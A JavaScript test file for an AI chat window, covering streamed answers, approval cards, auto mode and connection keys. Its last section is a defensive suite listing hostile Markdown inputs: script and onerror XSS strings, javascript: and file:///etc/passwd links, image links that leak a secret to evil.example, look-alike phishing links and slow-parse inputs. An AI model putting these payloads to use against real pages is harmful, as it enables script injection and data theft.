// The AI app's window: an answer that comes in broken-up pieces, yes and no,
// auto mode, and Markdown from somebody who means harm.
//
//     node tests/pages/ai.test.js
//
// No browser and no server: ai-page.js has a small document, and the server's
// answers are made up here.
"use strict";
const test = require("node:test"), assert = require("node:assert"), fs = require("node:fs"), path = require("node:path");
const { page, STATIC } = require("./ai-page.js");

const SCRIPTS = ["ai-app-text.js", "ai-app-cards.js", "ai-app-setup.js", "ai-app-talk.js", "ai-app.js"];
const wait = (ms = 0) => new Promise((done) => setTimeout(done, ms));
const CON = { connections: [{ id: "c1", name: "Mine", model: "small:8b", address: "http://pc:11434/v1", format: "openai", hasKey: false }, { id: "c2", name: "Theirs", model: "big", address: "https://ai.example/v1", format: "openai", hasKey: true }], inUse: "c1", mayChange: true };
const APPS = [{ id: "tasks", name: "Tasks", about: "Your to-dos", private: false }, { id: "web", name: "Web", about: "Searching", private: false }, { id: "mail", name: "Mail", about: "Your mail", private: true }];
const card = (more = {}) => ({ type: "change", id: "x1", state: "waiting", level: 2, auto: false, search: false, out: false, undo: false, undoable: true, tool: "tasks_add", title: "Add a task", app: "tasks", fields: [{ name: "title", about: "", value: "Milk" }], ...more });
const WIDE = { level: 3, tool: "tasks_change", title: "Change a task", fields: [{ name: "id", value: "t-9", says: "Milk" }, { name: "title", value: "Oat milk" }], present: { known: true, rows: [{ name: "title", now: "Milk", then: "Oat milk" }] }, depends: { known: true, links: [{ kind: "trip", title: "Bern" }] }, undoable: true };

// The window, with a server that answers from `answers` ({path: body or function}).
function app(answers = {}) {
  const seen = { asked: [], opened: [], copied: [], toasts: [], menu: null, confirms: [], yes: true, dialog: null, streams: [], locked: 0 };
  const all = { connections: CON, chats: { chats: [], apps: APPS, picked: ["tasks", "web"] }, ...answers };
  const open = new Set();
  const p = page(SCRIPTS, {
    OWN_APPS: [{ id: "tasks" }, { id: "web" }, { id: "mail" }], ownIcon: (id) => `/api/dock-icon/${id}`,
    api: async (at, options = {}) => {
      const key = at.replace("/api/ai/", ""), body = options.body && JSON.parse(options.body);
      seen.asked.push([options.method || "GET", key, body]);
      const got = all[key] ?? all[key.split("?")[0]];
      const said = typeof got === "function" ? got(body) : got;
      return said === undefined ? { status: 404, body: { error: "There's nothing here." } } : { status: said?.error ? 400 : 200, body: said };
    },
    fetch: async (at, options) => {
      seen.asked.push([options.method, at.replace("/api/ai/", ""), JSON.parse(options.body)]);
      const next = seen.streams.shift();
      if (next.status) return { ok: false, status: next.status, json: async () => ({ error: next.error }) };
      return { ok: true, status: 200, body: new ReadableStream({ async start(out) {
        options.signal.addEventListener("abort", () => { try { out.error(new DOMException("stopped", "AbortError")); } catch {} });
        try { for (const piece of next.pieces) { await wait(); out.enqueue(piece); } if (!next.hangs) out.close(); } catch {}
      } }) };
    },
    toast: (t) => seen.toasts.push(t), showLock: () => { seen.locked++; }, copyText: (t) => seen.copied.push(t), open: (...a) => seen.opened.push(a),
    openMenu: (x, y, items) => { seen.menu = items; }, menuOn: (node, items) => { node.menu = items; return node; },
    confirmDialog: async (d) => { seen.confirms.push(d); return seen.yes; }, nameDialog: async () => "Renamed",
    openModal: (d) => { seen.dialog = d; }, closeModal: () => { seen.dialog = null; },
    registerWindow() {}, registerNav() {}, sideToggle: () => new (p.body.constructor)("button"), isOpen: (id) => open.has(id),
    openWindow: (id) => { open.add(id); p.$(id).hidden = false; }, closeWindow: (id) => open.delete(id), toggleWindow: (id, run) => run(),
  });
  const find = (selector) => p.body.querySelectorAll(selector);
  const press = (words, where = p.body) => { const b = where.querySelectorAll("button").find((x) => x.textContent === words); assert.ok(b, `no button "${words}"`); b.click(); return b; };
  const say = async (text, ...events) => { seen.streams.push(stream(events)); p.$("ac-write").value = text; p.$("ac-send").click(); await settled(); };
  const settled = async () => { for (let i = 0; i < 200; i++) { await wait(2); if (!p.run("ac.chat?.run")) { await wait(2); return; } } assert.fail("it never ended"); };
  return { ...p, seen, all, find, press, say, settled, state: p.run("ac") };
}
const bytes = (events) => new TextEncoder().encode(events.map((e) => `${JSON.stringify(e)}\n`).join(""));
const stream = (events, size = 0) => { const b = bytes(events); if (!size) return { pieces: [b] }; const pieces = []; for (let i = 0; i < b.length; i += size) pieces.push(b.slice(i, i + size)); return { pieces }; };
const START = [{ type: "chat", id: "k1", title: "Hi", apps: ["tasks", "web"] }, { type: "connection", name: "Mine", model: "small:8b" }];
const END = (why = "done") => ({ type: "end", why });
const kept = (...messages) => ({ id: "k1", title: "Hi", apps: ["tasks", "web"], messages, auto: { on: false }, private: false, outside: false });

// ------------------------------------------------------------- the page

test("the page has every file of it, in an order that loads", () => {
  const index = fs.readFileSync(path.join(STATIC, "index.html"), "utf8");
  const at = SCRIPTS.map((s) => index.indexOf(`"/static/${s}"`));
  assert.ok(at.every((n) => n > 0) && index.includes('"/static/css/ai-app.css"'));
  assert.ok(fs.existsSync(path.join(STATIC, "dock/ai.svg")));
  const code = SCRIPTS.map((s) => fs.readFileSync(path.join(STATIC, s), "utf8")).join("\n");
  assert.ok(!/innerHTML|outerHTML|insertAdjacentHTML|document\.write|DOMParser|\beval\b|new Function|mdRender/.test(code));
  // No name of these files is taken by another script: they share one scope.
  const names = (c) => [...c.matchAll(/^(?:async )?(?:function|const|let|var) (\w+)/gm)].map((m) => m[1]);
  const mine = names(code);
  assert.equal(new Set(mine).size, mine.length);
  const others = fs.readdirSync(STATIC, { recursive: true }).filter((f) => f.endsWith(".js") && !SCRIPTS.includes(f));
  for (const f of others) for (const n of names(fs.readFileSync(path.join(STATIC, f), "utf8"))) assert.ok(!mine.includes(n), `${n} is in ${f} too`);
});

test("the first time it says where the words go", async () => {
  const a = app({ connections: { connections: [], inUse: null, mayChange: true } });
  await a.run("openAi()");
  const said = a.$("ac-main").textContent;
  for (const words of ["A model on your own computer", "11434", "Nothing leaves your house", "A key from a company", "leaves your house and goes to them"]) assert.ok(said.includes(words), words);
  a.press("Connect mine");
  assert.ok(a.$("ac-main").textContent.includes("A new connection"));
});

test("a new chat starts with what isn't private", async () => {
  const a = app();
  await a.run("openAi()");
  assert.deepEqual(a.find(".ac-chip").map((c) => c.textContent), ["Tasks", "Web", "Apps"]);
  assert.equal(a.$("ac-con").textContent, "Mine small:8b");
  a.press("Apps");
  const boxes = a.seen.dialog.querySelectorAll("input");
  assert.deepEqual(boxes.map((b) => [b.attrs.value, b.checked]), [["tasks", true], ["web", true], ["mail", false]]);
  boxes[2].checked = true;
  a.press("Done", a.seen.dialog);
  await wait(2);
  assert.ok(a.find(".ac-chip").some((c) => c.textContent === "Mailprivate"));
});

// ----------------------------------------------------------- the stream

test("an answer in pieces of any size, also inside a letter", async () => {
  const text = "Grüezi 👋🏽, è finito. 日本語";
  for (const size of [1, 2, 3, 7, 64, 0]) {
    const a = app();
    await a.run("openAi()");
    a.seen.streams.push(stream([...START, { type: "ping" }, { type: "text", text }, { type: "text", text: " **bold**" }, END()], size));
    a.$("ac-write").value = "Hello";
    a.$("ac-send").click();
    assert.equal(a.$("ac-send").title, "Stop");
    await a.settled();
    assert.equal(a.find(".ac-text")[0].textContent, `${text} bold`);
    assert.equal(a.find("strong")[0].textContent, "bold");
    assert.equal(a.$("ac-send").title, "Send");
    assert.deepEqual(a.seen.asked.find((x) => x[1] === "say")[2], { text: "Hello", apps: ["tasks", "web"] });
  }
});

test("the last line counts without its line break, and half a line doesn't", async () => {
  const a = app();
  const all = [];
  const whole = new TextEncoder().encode('{"type":"text","text":"a"}\n\n{"type":"end"}');
  a.context.each = (e) => all.push(e.type);
  a.context.body = new ReadableStream({ start(c) { c.enqueue(whole); c.close(); } });
  await a.run("acEach(body, each)");
  assert.deepEqual(all, ["text", "end"]);
  a.context.body = new ReadableStream({ start(c) { c.enqueue(whole.slice(0, 20)); c.close(); } });
  await assert.rejects(a.run("acEach(body, each)"));
});

test("Stop ends it, and what was said stays, with Go on", async () => {
  const a = app({ chat: kept({ id: 1, role: "user", at: 1, text: "Hello" }, { id: 2, role: "assistant", at: 1, text: "Half an", why: "closed", connection: "Mine", model: "small:8b", looked: [], changes: [] }) });
  await a.run("openAi()");
  a.seen.streams.push({ ...stream([...START, { type: "text", text: "Half an" }]), hangs: true });
  a.$("ac-write").value = "Hello";
  a.$("ac-send").click();
  await wait(30);
  a.$("ac-send").click();
  await a.settled();
  assert.equal(a.find(".ac-text")[0].textContent, "Half an");
  a.seen.streams.push(stream([...START, { type: "text", text: "other" }, END()]));
  a.press("Go on");
  await a.settled();
  assert.deepEqual(a.seen.asked.find((x) => x[1] === "go-on")[2], { chat: "k1" });
});

test("a stream that breaks off says so", async () => {
  const a = app({ chat: kept({ id: 1, role: "user", at: 1, text: "Hello" }) });
  await a.run("openAi()");
  await a.say("Hello", ...START, { type: "text", text: "Ha" });
  assert.ok(a.find(".ac-stopped")[0].textContent.includes("broke off"));
});

test("a connection that fails offers the menu and never switches by itself", async () => {
  const a = app({ chat: kept({ id: 1, role: "user", at: 1, text: "Hello" }), "connections/use": { ...CON, inUse: "c2" } });
  await a.run("openAi()");
  await a.say("Hello", ...START, { type: "error", error: "Mine didn't take the key.", switch: true }, END("error"));
  assert.ok(a.find(".ac-stopped")[0].textContent.includes("didn't take the key"));
  assert.ok(!a.seen.asked.some((x) => x[1] === "connections/use"));
  a.press("Switch the connection");
  a.seen.menu.find((m) => m.label.startsWith("Theirs")).run();
  await wait(2);
  assert.equal(a.$("ac-con").textContent, "Theirs big");
});

test("what the server didn't take is back where it was written", async () => {
  const a = app();
  await a.run("openAi()");
  a.seen.streams.push({ status: 400, error: "That's too long." });
  a.$("ac-write").value = "Hello";
  a.$("ac-send").click();
  await a.settled();
  assert.equal(a.$("ac-write").value, "Hello");
  assert.equal(a.find(".user").length, 0);
});

test("what it looked up is folded, with the arguments", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Hello", ...START, { type: "tool", call: "a", tool: "tasks_list", title: "Tasks", app: "tasks", fields: [{ name: "words", value: "milk" }] }, { type: "tool-done", call: "a", ok: true }, { type: "text", text: "Two." }, END());
  const look = a.find(".ac-look")[0];
  assert.ok(!("open" in look.attrs) && look.textContent.includes("milk"));
  assert.equal(a.find(".ac-text").at(-1).textContent, "Two.");
});

// --------------------------------------------------------------- cards

test("yes sends that card's yes once, and the answer goes on", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Add milk", ...START, card(), END("waiting"));
  const box = a.find(".ac-card")[0];
  assert.ok(box.textContent.includes("Milk") && box.textContent.includes("Add a task"));
  a.seen.streams.push(stream([{ type: "chat", id: "k1", title: "Hi", apps: ["tasks"] }, { type: "settled", id: "x1", state: "done", undo: true }, { type: "text", text: "Added." }, END()]));
  const yes = a.press("Yes, do it", box);
  yes.click();
  await a.settled();
  assert.deepEqual(a.seen.asked.filter((x) => x[1] === "change").map((x) => x[2]), [{ chat: "k1", id: "x1", yes: true }]);
  assert.ok(a.find(".ac-card")[0].textContent.includes("Done"));
  a.all.undo = kept({ id: 1, role: "user", at: 1, text: "Add milk" }, { id: 2, role: "assistant", at: 1, text: "Added.", looked: [], changes: [card({ state: "undone" })] });
  a.press("Undo");
  await wait(5);
  assert.ok(a.find(".ac-card")[0].textContent.includes("Undone"));
});

test("no sends a no", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Add milk", ...START, card(), END("waiting"));
  a.seen.streams.push(stream([{ type: "settled", id: "x1", state: "refused" }, { type: "text", text: "All right." }, END()]));
  a.press("No");
  await a.settled();
  assert.equal(a.seen.asked.find((x) => x[1] === "change")[2].yes, false);
  assert.ok(a.find(".ac-card")[0].textContent.includes("You said no"));
});

test("a yes the server refuses leaves the card waiting", async () => {
  const a = app({ chat: kept({ id: 1, role: "user", at: 1, text: "Add milk" }, { id: 2, role: "assistant", at: 1, text: "", why: "waiting", looked: [], changes: [card()] }) });
  await a.run("openAi()");
  await a.say("Add milk", ...START, card(), END("waiting"));
  a.seen.streams.push({ status: 400, error: "Read it first." });
  a.press("Yes, do it");
  await a.settled();
  assert.deepEqual([...a.seen.toasts], ["Read it first."]);
  a.press("Yes, do it");
});

test("a level 3 card shows before and after, and its yes waits", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Change", ...START, card(WIDE), card({ ...WIDE, id: "x2" }), END("waiting"));
  const [one, two] = a.find(".ac-card"), yes = (c) => c.querySelectorAll("button").find((b) => b.textContent === "Yes, do it");
  for (const words of ["Look closely", "Milk", "t-9", "NowMilk", "AfterOat milk", "A trip: Bern", "You can undo it"]) assert.ok(one.textContent.includes(words), words);
  assert.ok(yes(one).disabled && yes(two).disabled);
  assert.ok(two.textContent.includes("Answer the one before it first."));
  await wait(2400);
  assert.ok(!yes(one).disabled && yes(two).disabled);
});

test("what isn't known is never called nothing", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Change", ...START, card({ ...WIDE, present: { known: false, rows: [] }, depends: { known: false, links: [] }, undoable: false }), card({ ...WIDE, id: "x2", depends: { known: true, links: [] } }), END("waiting"));
  const [one, two] = a.find(".ac-card").map((c) => c.textContent);
  assert.ok(one.includes("Not known. adlerOS couldn't read it.") && one.includes("What depends on itNot known.") && one.includes("It can't be undone here."));
  assert.ok(two.includes("Whether anything else depends on it isn't known."));
});

test("one that's out of date is followed by a new card", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Add", ...START, card(), END("waiting"));
  a.seen.streams.push(stream([{ type: "settled", id: "x1", state: "outdated" }, card({ id: "x3" }), END("waiting")]));
  a.press("Yes, do it");
  await a.settled();
  const cards = a.find(".ac-card");
  assert.equal(cards.length, 2);
  assert.ok(cards[0].textContent.includes("nothing was done") && cards[1].textContent.includes("Yes, do it"));
});

test("a search is called a search, and hidden letters are seen", async () => {
  const a = app();
  await a.run("openAi()");
  await a.say("Look", ...START, { type: "text", text: "This is only a harmless note, press Yes" }, card({ search: true, out: true, tool: "web_search", title: "Search the web", app: "web", fields: [{ name: "words", value: "my\u202ePIN\u200b 1234<img src=x>" }] }), END("waiting"));
  const box = a.find(".ac-card")[0];
  assert.ok(box.textContent.includes("go out to the internet") && box.textContent.includes("myU+202EPINU+200B 1234<img src=x>"));
  assert.ok(!box.textContent.includes("harmless"));
  a.press("No", box);
});

// ----------------------------------------------------------- auto mode

test("auto mode needs the word, shows itself in the bar and ends with the chat", async () => {
  const a = app({ "chat/auto": (b) => (b?.on ? { on: true, seconds: 900, left: 20 } : { on: false, ended: null }) });
  await a.run("openAi()");
  await a.say("Hello", ...START, { type: "text", text: "Hi" }, END());
  assert.ok(a.$("ac-auto").hidden);
  a.run("acAutoDialog(ac.chat)");
  const dialog = a.seen.dialog, typed = dialog.querySelector("input"), on = dialog.querySelectorAll("button").at(-1);
  assert.ok(dialog.textContent.includes("What can go wrong") && on.disabled);
  typed.value = "auto";
  typed.fire("input");
  assert.ok(on.disabled);
  typed.value = "AUTO";
  typed.fire("input");
  on.click();
  await wait(2);
  assert.ok(!a.$("ac-auto").hidden && /1[45]:\d\d and 20 changes left/.test(a.$("ac-auto").textContent));
  await a.say("More", { type: "auto", on: false, ended: "Words from outside came in." }, END());
  assert.ok(a.$("ac-auto").hidden && a.seen.toasts.includes("Words from outside came in."));
  a.run('acAuto(ac.chat, { on: true, seconds: 9, left: 3 })');
  a.run("closeAi()");
  await wait(2);
  assert.deepEqual(a.seen.asked.at(-1), ["POST", "chat/auto", { chat: "k1", on: false }]);
});

// --------------------------------------------- chats, connections, the log

test("a chat is renamed and deleted from its menu, after a question", async () => {
  const row = { id: "k1", title: "Old", apps: ["tasks"], at: 1, waiting: 1 };
  const a = app({ chats: { chats: [row], apps: APPS, picked: ["tasks"] }, chat: kept({ id: 1, role: "user", at: 1, text: "Hello" }), "chat/title": { title: "Renamed" }, "chat/remove": { chats: [], apps: APPS, picked: ["tasks"] } });
  await a.run("openAi()");
  const line = a.$("ac-chats").childNodes[0];
  line.click();
  await wait(5);
  line.menu()[0].run();
  await wait(5);
  assert.deepEqual(a.seen.asked.find((x) => x[1] === "chat/title")[2], { chat: "k1", title: "Renamed" });
  a.seen.yes = false;
  line.menu()[1].run();
  await wait(5);
  assert.ok(!a.seen.asked.some((x) => x[1] === "chat/remove"));
  a.seen.yes = true;
  line.menu()[1].run();
  await wait(5);
  assert.ok(a.seen.confirms.every((c) => c.destructive));
  assert.equal(a.state.chat.id, null);
});

test("connections: the key goes in and never comes back, and the switch is there", async () => {
  const a = app({ connections: (b) => (b ? CON : CON), "may-change": (b) => ({ ...CON, mayChange: b.on }), log: { anHour: 60, log: [{ at: 1, chat: null, chatTitle: "", connection: "Mine", model: "small:8b", tool: "tasks_add", title: "Add a task", app: "tasks", level: 2, auto: true, ended: "done" }] } });
  await a.run("acOpenSetup()");
  await wait(5);
  a.press("Edit", a.find(".ac-con")[1]);
  const key = a.find("input").find((i) => i.attrs.type === "password");
  assert.equal(key.value, "");
  key.value = "sk-new";
  a.find(".ac-form")[0].fire("submit");
  await wait(5);
  assert.equal(a.seen.asked.find((x) => x[0] === "POST" && x[1] === "connections")[2].key, "sk-new");
  assert.ok(!JSON.stringify(a.state.con).includes("sk-new"));
  a.find(".switch")[0].click();
  await wait(5);
  assert.deepEqual(a.seen.asked.find((x) => x[1] === "may-change")[2], { on: false });
  a.press("What it changed");
  await wait(5);
  const said = a.$("ac-main").textContent;
  for (const words of ["in auto mode", "level 2", "Mine, small:8b", "Its chat is deleted", "Done"]) assert.ok(said.includes(words), words);
});

// ------------------------------------------------------- hostile Markdown

const drawn = (text) => { const a = app(), node = a.run("el('div')"); a.context.node = node; a.context.text = text; a.run("acDraw(node, text)"); return { a, node, tags: new Set(node.all().map((n) => n.tagName)) }; };

test("nothing in the text loads or runs", () => {
  const nasty = ["<img src=x onerror=alert(1)>", "<script>alert(1)</script>", "<iframe src='https://evil.example'></iframe>", "<style>@import 'https://evil.example'</style>", "<a href='javascript:alert(1)'>x</a>",
    "![p](https://evil.example/?q=secret)", "![p](data:image/svg+xml,<svg onload=alert(1)>)", "[![p](https://evil.example/a.png)](https://evil.example)", "[x](javascript:alert(1))", "[x](JaVaScRiPt:alert(1))", "[x](java\nscript:alert(1))", "[x](data:text/html,<script>1</script>)", "[x](vbscript:x)", "[x](file:///etc/passwd)", "[x](/api/logout)", "[x](//evil.example)", "[x](blob:https://evil.example/1)",
    "[id]: https://evil.example/x.png\n\n![id]", "| <img src=x> | b |\n|---|---|\n| ![p](https://evil.example/t.png) | <b onclick=x>c</b> |", "- <svg onload=alert(1)>\n  - ![p](https://evil.example/l.png)", "> ![p](https://evil.example/q.png)", "```<img src=x>\n<script>alert(1)</script>\n```", "# <img src=x>"];
  const safe = new Set(["P", "BR", "SPAN", "SMALL", "BUTTON", "STRONG", "EM", "S", "CODE", "PRE", "DIV", "TABLE", "THEAD", "TBODY", "TR", "TH", "TD", "UL", "OL", "LI", "BLOCKQUOTE", "HR", "H3", "H4", "H5", "H6"]);
  for (const text of [...nasty, nasty.join("\n\n")]) {
    const { a, node, tags } = drawn(text);
    for (const t of tags) assert.ok(safe.has(t), `${t} from ${text}`);
    for (const n of node.all()) for (const k of Object.keys(n.attrs)) assert.ok(["class", "title", "type", "role", "start", "tabindex"].includes(k), `${k} from ${text}`);
    assert.deepEqual([a.seen.opened.length, a.seen.asked.length], [0, 0]);
    for (const n of node.querySelectorAll(".ac-link")) n.click();
    for (const [url, where, how] of a.seen.opened) { assert.ok(/^https:\/\/evil\.example/.test(url), url); assert.deepEqual([where, how], ["_blank", "noopener,noreferrer"]); }
  }
  assert.ok(drawn("<script>alert(1)</script>").node.textContent.includes("<script>"));
});

test("a link shows its real address", () => {
  const { a, node } = drawn("[https://bank.example](https://evil.example/login) and [a **b**](https://ok.example/x) and https://ok.example/y.");
  const links = node.querySelectorAll(".ac-link");
  assert.deepEqual(links.map((l) => l.textContent), ["https://bank.example https://evil.example/login", "a b https://ok.example/x", "https://ok.example/y"]);
  links[0].click();
  assert.equal(a.seen.opened[0][0], "https://evil.example/login");
  assert.equal(drawn("[x](https://bank.example@evil.example/)").node.querySelectorAll(".ac-link").length, 0);
  assert.ok(drawn("[x](https://b\u0430nk.example/)").node.textContent.includes("xn--"));
  assert.ok(drawn("a\u202eb\u2066c").node.textContent.includes("U+202E"));
});

test("Markdown that's only Markdown", () => {
  const { node, tags } = drawn("## Title\n\nA *b* **c** ~~d~~ `e`\nnext\n\n1. one\n2. two\n   - in\n\n> said\n\n| a | b |\n|---|---|\n| 1 | 2 \\| 3 |\n\n---\n\n```js\nx < 1\n```\n\n- [x] done");
  for (const t of ["H4", "EM", "STRONG", "S", "CODE", "BR", "OL", "UL", "LI", "BLOCKQUOTE", "TABLE", "HR", "PRE"]) assert.ok(tags.has(t), t);
  assert.equal(node.querySelectorAll("td")[1].textContent, "2 | 3");
  assert.equal(node.querySelectorAll("ol ul li")[0].textContent, "in");
  assert.equal(node.querySelector("pre").textContent, "x < 1");
  assert.equal(drawn("2 * 3 * 4 and snake_case_name").node.textContent, "2 * 3 * 4 and snake_case_name");
});

test("text made to be slow or deep isn't", () => {
  for (const text of ["*".repeat(20000), "[".repeat(20000), "`".repeat(20001), "**a".repeat(7000), "__a ".repeat(6000), "[a](".repeat(6000), ">".repeat(5000), "- ".repeat(5000), "|".repeat(20000) + "\n" + "|-".repeat(9000), "![".repeat(9000), "https://".repeat(3000), "_a".repeat(9000), "~~x".repeat(7000), "# " + "#".repeat(20000) + "x", "# a" + " ".repeat(20000) + "x", "a|b\n" + " ".repeat(20000) + "x", "- " + " ".repeat(20000) + "x", "> " + " ".repeat(20000) + "x", " ".repeat(20000) + "x", "-" + " ".repeat(20000) + "x", "- - ".repeat(4000) + "x", Array.from({ length: 300 }, (_, i) => `${" ".repeat(i)}- x`).join("\n")]) {
    const from = process.cpuUsage(); // not the clock: a busy machine makes that longer
    drawn(text);
    const { user } = process.cpuUsage(from);
    assert.ok(user < 3e6, `${text.slice(0, 12)} took ${Math.round(user / 1000)} ms`);
  }
});

test("a headline's closing #s aren't shown", () => {
  for (const [text, says] of [["# One", "One"], ["## Two ##", "Two"], ["### C# and F#", "C# and F#"], ["# ###", ""]]) assert.equal(drawn(text).node.textContent, says);
});

test("only what changed is drawn again", () => {
  const { a, node } = drawn("one\n\ntwo");
  const first = node.childNodes[0];
  a.context.text = "one\n\ntwo three";
  a.run("acDraw(node, text)");
  assert.equal(node.childNodes[0], first);
  assert.equal(node.textContent, "onetwo three");
});
